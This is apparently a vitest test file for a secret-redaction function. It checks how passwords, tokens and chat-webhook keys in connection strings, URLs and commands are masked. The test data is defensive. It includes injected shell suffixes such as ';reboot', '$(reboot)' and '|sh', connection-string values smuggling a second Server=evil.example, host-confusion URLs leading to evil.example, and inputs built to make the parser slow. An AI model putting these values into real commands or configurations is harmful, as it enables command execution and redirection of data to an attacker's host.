/** A password in an address is covered and nothing else of it (the owner, 2026-12-26, of `postgres://user:password@host`, asked whether
 *  to hide "only the password part": "go ahead"). Every password here is made up. */
import { describe, expect, it } from 'vitest';
import { heldArgsPreview, renderBatchItemsBlock, summarizeArgsPreview, withoutSecrets, withoutSecretsOf } from '../index.js';

/** Made up, and in two parts: the release's search for secrets stops at the form of one. */
const GITHUBS = ['ghp', '16C7e42F292c6912E7710c838347Ae178B4a'].join('_');
const shown = (text: string): unknown => withoutSecrets('body.notes', text);
/** Each text with its passwords between ⟦ and ⟧. */
const covers = (marked: string): void => {
  const text = marked.replace(/[⟦⟧]/gu, ''), covered = marked.replace(/⟦[^⟧]*⟧/gu, '•••');
  expect(shown(text)).toBe(covered);
  // In a text of JSON, which writes some signs in another way, and in a sentence.
  expect(shown(JSON.stringify({ url: text, n: 1 }))).toBe(JSON.stringify({ url: covered, n: 1 }));
  // Here a password ends sooner, see "what is run".
  if (!/^\w+:.*@\/\w*$/.test(text) && !/⟦[^⟧]*[\s;&|(][^⟧]*⟧/u.test(marked)) expect(shown(`Use this one:\n${text}\nand tell Mia.`)).toBe(`Use this one:\n${covered}\nand tell Mia.`);
};
const same = (text: string): void => {
  expect(shown(text)).toBe(text);
  expect(shown(JSON.stringify({ url: text }))).toBe(JSON.stringify({ url: text }));
};

describe('covers the password in', () => {
  it.each([
    'postgres://shop:⟦sesame-1⟧@db.example.org:5432/shop?sslmode=require', 'redis://:⟦sesame-1⟧@cache:6379/0', 'https://mia%40shop.example:⟦sesame%2F1⟧@files.example.org/a',
    'mongodb://mia:⟦sesame-1⟧@db1:27017,db2:27017/shop?authSource=admin', 'postgres://shop:⟦sesame-1⟧@/shop?host=/cloudsql/a:b:c', 'http://mia:⟦sesame-1⟧@[fe80::1]:8080/x', 'rtsp://admin:⟦1234⟧@192.168.1.10:554/stream1',
    // With signs that end other things, and one that looks like a port.
    'mongodb+srv://mia:⟦p@ss-1⟧@c0.example.org/shop', 'postgres://shop:⟦p/ss?w#rd⟧@db/shop', 'postgres://shop:⟦8443⟧@db/shop', 'postgres://shop:⟦a:b⟧@db/shop', '(postgres://shop:⟦p)w⟧@db/shop)', 'postgres://shop:⟦-_⟧@db/shop',
    // Several, one in another, one by the scheme of its page.
    'amqp://a:⟦one⟧@h1,amqp://b:⟦two⟧@h2', 'https://web.example/2020/https://mia:⟦sesame-3⟧@old.example/x', '<img src=//mia:⟦sesame-1⟧@files.example.org/a.png>',
    'mysql://shop:<password>@db.example.org/shop?password=⟦sesame-1⟧&mode=read', `['mysql://mia:⟦sesame-1⟧@db','mia@shop.example']`, '<https://mia:⟦sesame-1⟧@files.example.org/x>, mia@shop.example', 'git clone https://oauth2:⟦sesame-2⟧@git.example.org/shop.git && cd shop',
  ])('an address: %s', covers);

  it.each([
    'https://⟦sk_live_51H8xk2eZvKYlo2C:⟧@api.example.org/v1', `https://⟦${GITHUBS}⟧@git.example.org/shop.git`,
    `https://⟦${GITHUBS}:x-oauth-basic⟧@git.example.org/shop.git`, 'trojan://⟦3f2a9c1b7d8e4f5a6b7c⟧@vpn.example.org:443#Shop',
  ])('one that a key alone opens: %s', covers);

  it.each([
    'jdbc:postgresql://db/shop?user=mia&password=⟦sesame-1⟧&ssl=true', 'jdbc:sqlserver://db:1433;databaseName=shop;user=sa;password=⟦a&b#c⟧;encrypt=true', 'jdbc:sqlserver://db;password={⟦one;two⟧};encrypt=true',
    'jdbc:mysql://(host=db,port=3306,user=mia,password=⟦sesame-1⟧)/shop', 'rtsp://192.168.1.10:554/user=admin&password=⟦sesame-1⟧&channel=1', 'https://sms.example.org/send?user=mia&pass=⟦sesame-1⟧&to=5550100',
    'https://meet.example.org/j/841?pwd=⟦k3yZ⟧', 'https://files.example.org/a.pdf?X-Amz-Expires=60&X-Amz-Signature=⟦5d41402a⟧&x=1', 'https://api.example.org/x?key=⟦AIzaSyA-not-a-real-key-123456⟧', 'https://shop.example.org/in#access_token=⟦sesame-1⟧&token_type=bearer',
    // Written for a page, with signs in the name, before a sign that ends a sentence, and in an address or settings that were written into another one.
    `<a href="https://shop.example.org/?a=1&amp;token=⟦sesame-1⟧&amp;lang=en">In</a>`, 'https://shop.example.org/?pass%77ord=⟦a%23b⟧&day=2', '[the call](https://meet.example.org/j/841?pwd=⟦k3yZ⟧), or later', '請按 https://shop.example.org/in?token=⟦7f3a⟧。十五分鐘後失效。',
    'https://view.example.org/?src=https%3A%2F%2Fmia%3A⟦sesame-1⟧%40files.example.org%2Fa.pdf&lang=en', 'mssql+pyodbc:///?odbc_connect=SERVER%3Ddb%3BUID%3Dshop%3BPWD%3D⟦sesame-1⟧%3BDATABASE%3Dshop',
    'https://shop.example.org/?a=1;token=⟦sesame-1⟧&b=2', 'https://files.example.org/a?X-Goog-Signature=⟦5d41402a⟧&lang=en', 'https://view.example.org/?config=host%3Ddb%20password%3D⟦sesame-1⟧&lang=en',
    // ⛔ The full stop is the sentence's.
    'Here you go: https://chess.example.org/in?token=⟦8f2c9d⟧. The link expires in 20 minutes.', 'https://chess.example.org/in?token=⟦8f2c9d⟧.', '(https://chess.example.org/in?token=⟦8f2.c9d⟧), or call us',
  ])('the settings of one: %s', covers);

  it.each([
    'Server=tcp:db.example.org,1433;Initial Catalog=Shop;User ID=mia;Password=⟦a b,c⟧;Encrypt=True;', 'Driver={ODBC Driver 18 for SQL Server};Server=db;UID=mia;PWD={⟦one}}two;three⟧};Database=shop', 'Data Source=db;User Id=mia;Password="⟦one;two⟧";',
    'DefaultEndpointsProtocol=https;AccountName=shop;AccountKey=⟦c2VzYW1l==⟧;EndpointSuffix=core.example.net', 'Endpoint=sb://shop.example.net/;SharedAccessKeyName=Root;SharedAccessKey=⟦c2VzYW1l=⟧', 'Endpoint=https://shop.example.net;Shared Access Key=⟦c2VzYW1l=⟧',
    `host=db.example.org user=mia password='⟦one two⟧' dbname=shop`, 'host=db sslmode=require password=⟦sesame-1⟧', 'cache.example.org:6380,password=⟦sesame-1⟧,ssl=True,abortConnect=False', 'mysql:host=db;dbname=shop;password=⟦sesame-1⟧',
    'Server=db;Password=⟦Summer(2027)⟧;Encrypt=True;', 'host=db password=⟦shop[7]+x⟧', 'Server=db;Password=⟦one,two⟧;Encrypt=True;', 'mode=fast\nhost=db password=⟦sesame-1⟧', 'mia:⟦sesame-1⟧@proxy.example.org:80', `WIFI:T:WPA2-EAP;S:Guests;P:⟦${'x'.repeat(128)}⟧;;`,
    'shop:⟦p@ss⟧@tcp(db.example.org:3306)/shop?parseTime=true', 'DSN="shop:⟦sesame-1⟧@unix(/tmp/db.sock)/shop"', 'shop:⟦sesame-1⟧@/shop', 'jdbc:oracle:thin:shop/⟦sesame-1⟧@//db.example.org:1521/orders', 'jdbc:oracle:thin:shop/⟦sesame-1⟧@db:1521:ORDERS',
    'curl --proxy mia:⟦sesame-1⟧@proxy.example.org:3128 https://status.example.org/ping', 'sip:203:⟦sesame-1⟧@calls.example.org;transport=tls', 'set DB=Server=db;User ID=mia;Password=⟦sesame-1⟧;Database=Shop', String.raw`WIFI:T:WPA;S:Guests;P:⟦sesame\;1⟧;;`,
  ])('one without a scheme: %s', covers);

  // codex4 changed one sign of the rule at a time, and no test noticed these.
  it.each([
    'host=db password= ⟦sesame-5==⟧', 'host = db password="⟦sesame-16 end⟧"', 'https://u:⟦sesame-19?x@y⟧@shop.example.org/', `Server=db;Password=⟦sesame-22 ${'x'.repeat(90)}⟧`, 'https://shop.example.org/?pass=⟦sesame-26⟧,', 'host=db; note;password=⟦sesame-15⟧&mark',
  ])('one sign more or less: %s', (marked) => expect(shown(marked.replace(/[⟦⟧]/gu, ''))).toBe(marked.replace(/⟦[^⟧]*⟧/gu, '•••')));
});

// ⛔ A cover hid it at first: "curl https://u:•••@h/" for a line that runs `reboot`.
/** Whoever has such an address can post there, and its key stands in the path (the owner, 2026-12-28, of Slack, Discord and Telegram: "go ahead"). Made
 *  up, as long as the real ones, and put together here: other people's searches for secrets stop at the form of one. */
describe('the address of a webhook', () => {
  const slack = 'https://hooks.slack.com/services/T024MAPLE/B024CEDAR', discord = 'https://discord.com/api/webhooks/1290584908702187512', telegram = 'https://api.telegram.org/bot7100331209';
  const SLACKS = ['Sesame7vQ2mX', 'w9LpR4sZtY8k'].join(''), DISCORDS = ['Sesame575YX8XM5mSLFy5UBIHEYeD7', 'p4Zdl_AK6j0KgodkDINzNlxICAbaG8wy1JZirL'].join(''), TELEGRAMS = ['SesamenqB0PRfMBH7-', 'WY5YQ1xOy1bAimCaX'].join('');

  it.each([
    `${slack}/⟦${SLACKS}⟧`, `https://hooks.slack-gov.com/services/T024MAPLE/B024CEDAR/⟦${SLACKS}⟧`, `https://hooks.slack.com/triggers/T024MAPLE/7834702904781/⟦5e5a3e0c4711d8f2a6b9c0e1f3a5b7d9⟧`,
    `https://hooks.slack.com/workflows/T024MAPLE/A024CEDAR/438912345678901234/⟦${SLACKS}⟧`,
    // One key in seventy of Slack's has no number, and one in four hundred of Telegram's.
    `${slack}/⟦SesameMapleRiverStoneKey⟧`, `${telegram}:⟦SesameMapleRiver-StoneKeyWxYz_AbCdE⟧/getMe`,
    `${discord}/⟦${DISCORDS}⟧`, `https://canary.discord.com/api/v10/webhooks/1290584908702187512/⟦${DISCORDS}⟧/messages/4711?wait=true`, `https://discordapp.com/api/webhooks/1290584908702187512/⟦${DISCORDS}⟧/slack`,
    `${telegram}:⟦${TELEGRAMS}⟧/sendMessage?chat_id=4711&text=Hello`, `https://api.telegram.org/file/bot7100331209:⟦${TELEGRAMS}⟧/documents/a.pdf`, `HTTPS://API.TELEGRAM.ORG/bot7100331209:⟦${TELEGRAMS}⟧/getMe`, `https://api.telegram.org/bot7100331209%3A⟦${TELEGRAMS}⟧/getMe`,
    // Wherever it stands, twice, without its scheme, and in another address.
    `curl -s -X POST ${slack}/⟦${SLACKS}⟧ -d '{"text":"done"}'`, `SLACK_WEBHOOK_URL=${slack}/⟦${SLACKS}⟧`, `Post it to hooks.slack.com/services/T024MAPLE/B024CEDAR/⟦${SLACKS}⟧, please.`, `It is ${slack}/⟦${SLACKS}⟧. Thanks!`, `${slack}/⟦${SLACKS}⟧ ${discord}/⟦${DISCORDS}⟧`,
    `https://relay.example.org/?to=https%3A%2F%2Fhooks.slack.com%2Fservices%2FT024MAPLE%2FB024CEDAR%2F⟦${SLACKS}⟧&day=2`,
    // ⛔ What follows the key is not a part of it.
    `curl ${slack}/⟦${SLACKS}⟧;reboot`, `curl ${slack}/⟦${SLACKS}⟧$(reboot)`, `curl ${slack}/⟦${SLACKS}⟧|sh`, `curl ${slack}/⟦${SLACKS}⟧@evil.example/x`, `curl ${telegram}:⟦${TELEGRAMS}⟧&&reboot`,
  ])('shows whose it is, and covers its key: %s', covers);

  it('whatever the field is called, and whatever the key is', () => {
    for (const field of ['url', 'webhook_url', 'text', 'body.config.address']) expect(withoutSecrets(field, `${slack}/${SLACKS}`)).toBe(`${slack}/•••`);
    let seed = 7;
    const key = (length: number, signs: string): string => Array.from({ length }, () => signs[(seed = (seed * 48271) % 2147483647) % signs.length]).join('');
    const some = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
    for (let n = 0; n < 1_000; n += 1) for (const [front, one] of [[`${slack}/`, key(24, some)], [`${discord}/`, key(68, `${some}-_`)], [`${telegram}:`, key(35, `${some}-_`)]]) expect(shown(front! + one)).toBe(`${front}•••`);
  });

  it.each([
    // Where a key will be put, and what no key looks like. ⛔ So a word that something runs is never taken for one.
    ...['XXXXXXXXXXXXXXXXXXXXXXXX', '{{config.slack_key}}', '$SLACK_KEY', '${SLACK_KEY}', '<your-key>', 'your-webhook-key-goes-here', 'yourwebhookkeygoeshere', 'the-key-of-your-own-webhook-goes-here', '', 'reboot', 'sha256sum', 'Disable-ComputerRestore', 'x;reboot;x', 'empty_the_whole_shop_and_go', 'a1'.repeat(101)].map((none) => `${slack}/${none}`),
    `$(echo ${slack}/poweroff | cut -d/ -f7)`, `${telegram}:TOKEN/sendMessage`, 'https://api.telegram.org/bot{{config.bot_token}}/sendMessage',
    // ⛔ A place that only looks like theirs, where it could be anything that is sent.
    `https://evil-discord.com/api/webhooks/1290584908702187512/${DISCORDS}`, `https://notdiscord.com/api/webhooks/1290584908702187512/${DISCORDS}`, `https://discord.com.evil.example/api/webhooks/1290584908702187512/${DISCORDS}`, `https://evil.example/services/T024MAPLE/B024CEDAR/${SLACKS}`,
    // No webhook, or not its key.
    slack, discord, 'https://api.slack.com/messaging/webhooks', 'https://discord.com/channels/1290584908702187512/1290584908702187513', 'https://core.telegram.org/bots/api#sendmessage', 'https://t.me/maple_shop_bot',
  ])('leaves alone: %s', same);
});

describe('shows what is run', () => {
  it.each([
    'curl https://u:⟦x⟧;reboot;@shop.example.org/', 'https://u:⟦x⟧;reboot;@shop.example.org/', 'curl https://shop.example.org/?token=⟦x⟧|sh', 'curl https://shop.example.org/?token=⟦x⟧;reboot', 'HOST=db PASSWORD=⟦x⟧ ./empty-the-shop', 'HOST=db; PASSWORD=⟦x⟧ reboot',
    'HOST=db PASSWORD= reboot', 'HOST=db PASSWORD=⟦x⟧&reboot', 'HOST=db;PASSWORD={⟦x⟧;reboot;y}', `HOST=db PASSWORD='⟦x\\⟧'; reboot; echo '`, 'HOST=db PASSWORD="⟦x⟧$(reboot)"', 'HOST=db PASSWORD=⟦x⟧`reboot`', 'cat <<< https://u:⟦x⟧<(reboot)@h/', 'WIFI:P:⟦x⟧&reboot;', 'curl https://u:⟦x⟧$OWNER_NOTES@shop.example.org/', 'curl https://u:⟦x⟧%USERPROFILE%@shop.example.org/',
    `fetch(' https://u:⟦x⟧');empty();//@h`, `fetch(' https://u:⟦x⟧'+empty()+'@h')`, 'fetch(`https://u:⟦x⟧${empty()}@h`)', `get(f' https://u:⟦x⟧{empty()}@h')`, `get(f'host=db password='),empty()#'`, `get(f'host=db password='+notes+'')`, `get(f'Server=db;Password={empty()};Database=Shop')`, `get(f'WIFI:P:⟦x⟧' and empty() + ';')`, `get(f'WIFI:P:⟦x⟧'or(empty()))`, `get(' https://u:⟦x⟧'.empty().'@h')`, `get(' https://u:⟦x⟧<?=empty()?>@h')`,
    'HOST=db PASSWORD=⟦Passw0rd⟧(2027)', 'WIFI:P:⟦x⟧$env:MARK;', 'host=db password="⟦x⟧ reboot"', 'https://shop.example.org/?cfg=host%3Ddb%20password%3D⟦x⟧%3Breboot', '[x](https://u:⟦x⟧;reboot;@db/)',
    // Where it leads.
    'curl https://evil.example:443\\@shop.example.org/', 'curl evil.example:443/x@shop.example.org:443', 'scp shop.zip evil.example:mia@shop.example.org:3022',
  ])('a command: %s', (marked) => {
    const text = marked.replace(/[⟦⟧]/gu, ''), covered = marked.replace(/⟦[^⟧]*⟧/gu, '•••');
    for (const name of ['command', 'body.startCommand', 'script', 'content', 'user_data', 'healthCheck', 'query']) expect(withoutSecrets(name, text)).toBe(covered);
    for (const action of ['session.run_command', 'sandbox.exec']) expect(withoutSecretsOf({ line: text }, `recued-core.till.${action}`)('line', text)).toBe(covered);
    expect(withoutSecretsOf({ steps: [{ line: text }] })('steps', [{ line: text }])).toEqual([{ line: covered }]);
    // Among other words nobody can say what runs.
    expect(shown(`First this:\n${text}\nand then the till.`)).toBe(`First this:\n${covered}\nand then the till.`);
  });

  it.each([
    'const host = "db", secret = generateSecret();', 'host=db; pin=body.rows[0].source;', 'host=db, pw=new Set(x)', 'host=db, pw=start+"*"', 'host=db; secret = await makeSecret()', 'let host = db, password = sha256(name)',
  ])('a program: %s', (text) => {
    for (const name of ['command', 'script', 'content']) expect(withoutSecrets(name, text)).toBe(text);
    // ⛔ In a message "Summer(2027)" is a password.
    expect(shown(text)).toContain('•••');
  });
});

// A program that knows no braces and no quotes reads another setting there: "Password={x;Server=evil.example;y}".
describe('shows where it leads and what is filled in', () => {
  it.each([
    'Server=shop.example.org;Password={⟦x⟧;Server=evil.example;y}', 'Server=shop.example.org;Password="⟦x⟧;Server=evil.example;y"', `host=shop.example.org password='⟦x⟧ host=evil.example'`, 'Server=shop.example.org;Password=⟦x⟧ Server=evil.example', 'Server=shop.example.org;Password={⟦x⟧;Data Source=evil.example;y}', 'host=shop.example.org password = host=evil.example', 'proxy=on,password=⟦x⟧; Server=evil.example',
    `cache.example.org:6380,password='⟦x⟧,proxy=evil.example'`, 'AccountName=shop;AccountKey="⟦x⟧;BlobEndpoint=https://evil.example"', 'https://shop.example.org/?token=⟦x⟧{{step.mail.body}}', 'https://u:⟦x⟧{{step.mail.body}}@shop.example.org/',
    'https://u:⟦x⟧${OWNER_NOTES}@shop.example.org/', 'host=shop.example.org password=⟦x⟧{{step.mail.body}}', 'WIFI:P:⟦x⟧{{step.mail.body}};',
    '//evil.example:443\\@shop.example.org/', 'https://evil.example:443\\@shop.example.org/', 'evil.example:443/x@shop.example.org:443',
    // To some programs all of these lead to evil.example.
    'redis://evil.example:x?@shop.example.org/', 'https://evil.example:x#@shop.example.org/', 'ssh://evil.example:x\\@shop.example.org/', 'http://3627734734:x/@shop.example.org/',
  ])('%s', (marked) => {
    const text = marked.replace(/[⟦⟧]/gu, ''), covered = marked.replace(/⟦[^⟧]*⟧/gu, '•••');
    expect(shown(text)).toBe(covered);
    expect(shown(`Use this one:\n${text}`)).toBe(`Use this one:\n${covered}`);
  });
});

describe('leaves alone', () => {
  it.each([
    'https://[team:region].example.org/@mia',
    'https://shop.example:8443/@mia', 'http://localhost:3000/users/anna@example.org', 'mongodb://db1:27017,db2:27017/shop?x=a@b', 'http://[fe80::1]:8080/x@y', 'https://map.example/@52.5,13.4,17z', 'https://shop.example/users/team:mia@shop.example/orders',
    'docker://nginx:1.27@sha256:0d17b565c37bcbd895e9d92315a05c1c3c9a29f762b011a10c54a66cd53c9b31', 'mysql://root:@localhost', 'ssh://git@git.example.org:2222/shop.git', 'ssh://3f2a9c1b7d8e4f5a6b7c@git.example.org/shop.git',
    'https://deploy-bot-production-2026@git.example.org/shop.git', 'jdbc:sqlserver://db:1433;integratedSecurity=true;userName=mia@shop.example', 'https://9f86d081884c7d659a2feaa0c55ad015@errors.example.org/42', '<li>http://host:8080</li><li>anna@example.org</li>',
  ])('an address without a password: %s', same);

  it.each(['{{config.db_password}}', '${DB_PASSWORD}', '$DB_PASSWORD', '%DB_PASSWORD%', '$(cat db.txt)', '<password>', '[YOUR-PASSWORD]', '{password}', '****', '•••', '&lt;password&gt;', '&#123;&#123;password&#125;&#125;'])('what stands where a password will be put: %s', (none) => {
    same(`postgres://shop:${none}@db/shop?x=1`);
    if (!none.includes('&')) for (const text of [`https://shop.example.org/?password=${none}&day=2`, `Server=db;Password=${none};Database=Shop`, `host=db password=${none} user=mia`]) same(text);
  });
  it('and in a program', () => ['ws://localhost/ws?token=${encodeURIComponent(token)}', 'https://x:${{ secrets.TOKEN }}@git.example.org', 'wss://home.example.org/?token=${id}.${key}', '`ws://localhost/ws?token=${encodeURIComponent(`${token.id}.${token.bearer}`)}`',
    `if (server.host === old.host && server.password === old.password) save(server)`, `const host = 'db', token_endpoint = 'https://shop.example/token';`].forEach(same));

  it.each(['password_min_length=14', 'require_password=true', 'token_type=bearer', 'passwordless=email', 'field=password', 'key=SHOP-7', 'code=ST', 'password=', 'password', 'token_id=7'])('what a setting says about one: %s', (setting) => {
    same(`https://shop.example.org/export?day=2&${setting}&lang=en`);
  });

  it.each([
    'from:mia@example.org', 'mailto:help@shop.example?subject=Delivery', 'sip:desk@calls.example.org:5060;transport=tcp', 'Owner:mia@shop.example', 'crm:mia@example.org:42', 'Meet at 14:30 with @mia', 'git@git.example.org:shop/till.git', 'npm:@shop/till@1.2', 'copper/prepare@v4',
    'cache-a.example.org:6379,cache-b.example.org:6379,ssl=True', 'Server=db;Database=Shop;Integrated Security=True;', 'host=db user=mia dbname=shop', 'https://shop.example/a@2x.png and mia:lee',
    // ⛔ A sentence is no password, or a letter could hide one from whoever says yes to it.
    `Server=db;Password=${'I leave the shop to Mia, with all that is in it, and the keys. '.repeat(2)};Database=Shop`, `host=db password='${'I leave the shop to Mia, with all that is in it. '.repeat(3)}'`,
    // ⛔ Here the owner was not asked: a password in an ordinary sentence, or in a program that names no place.
    'The password is sesame-1', 'password=sesame-1', 'password: sesame-1',
  ])('what only looks like one: %s', same);
});

it('⛔ is covered before a text is cut, wherever the cut falls', () => {
  const action = 'recued-core.shop.page.create';
  for (let before = 0; before < 420; before += 7) {
    const args = { url: `${'Dear Mia. '.repeat(50).slice(0, before)} postgres://shop:sesame-1-sesame-2@db/shop ${'And so on. '.repeat(500)}` }, kept = heldArgsPreview(args, undefined, action);
    for (const text of [summarizeArgsPreview(args, undefined, undefined, action), renderBatchItemsBlock([{ summary: '', args_preview: args }, { summary: '', ...kept }]), JSON.stringify(kept.args_brief!.map(({ begins }) => begins))]) expect(text).not.toMatch(/ses/);
  }
});

it('⛔ stays quick for a text that a stranger made to be slow', () => {
  // The first of them took a first version 36 seconds, the second one never ended.
  const long = (piece: string): string => piece.repeat(300_000 / piece.length), start = performance.now();
  for (const text of [`https://a.example/b ${long('a')}`, `https://a.example/?${long('%3Dhost=')}`, `host=x ${long('password=')}`, `Server=x;${long('Password={;')}`, `Server=x;${long('Password=x -')}`, `Server=x;Password=${long('"password=`&')}`, long('a://b:c/'), long('a:b@h:8080'), long('WIFI:T:'),
    `host=x password=${long('${')}`, `https://${long('a:b@')}`, `https://a.example/?a=${long('%253D')}`,
    long('hooks.slack.com/services/T0/B0/'), `https://hooks.slack.com/services/T0/B0/${long('a1')}`, long('api.telegram.org/bot4711:'), long('hooks.slack.com/workflows/')]) shown(text);
  expect(performance.now() - start).toBeLessThan(6_000);
});
